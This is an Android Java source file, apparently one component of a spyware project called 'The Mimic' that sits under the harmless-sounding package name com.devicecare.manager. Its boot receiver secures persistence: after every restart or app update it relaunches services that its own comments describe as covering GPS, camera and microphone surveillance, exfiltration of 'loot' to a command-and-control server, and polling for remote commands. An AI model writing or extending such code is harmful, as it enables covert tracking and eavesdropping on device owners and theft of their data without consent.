package com.devicecare.manager;

import android.content.BroadcastReceiver;
import android.content.Context;
import android.content.Intent;
import android.os.Build;

/**
 * The Mimic — Boot Receiver
 * Persistence Tier 1: Automatically restarts all services on device boot.
 */
public class BootReceiver extends BroadcastReceiver {

    @Override
    public void onReceive(Context context, Intent intent) {
        String action = intent.getAction();
        if (action == null) return;

        if (action.equals(Intent.ACTION_BOOT_COMPLETED)
                || action.equals(Intent.ACTION_LOCKED_BOOT_COMPLETED)
                || action.equals("android.intent.action.QUICKBOOT_POWERON")
                || action.equals(Intent.ACTION_MY_PACKAGE_REPLACED)) {

            // Start foreground service (GPS, camera, mic)
            Intent fgIntent = new Intent(context, MimicForegroundService.class);
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                context.startForegroundService(fgIntent);
            } else {
                context.startService(fgIntent);
            }

            // Start exfil service (sends loot to C2)
            context.startService(new Intent(context, MimicExfilService.class));

            // Start C2 polling service (receives commands)
            context.startService(new Intent(context, MimicFCMService.class));
        }
    }
}
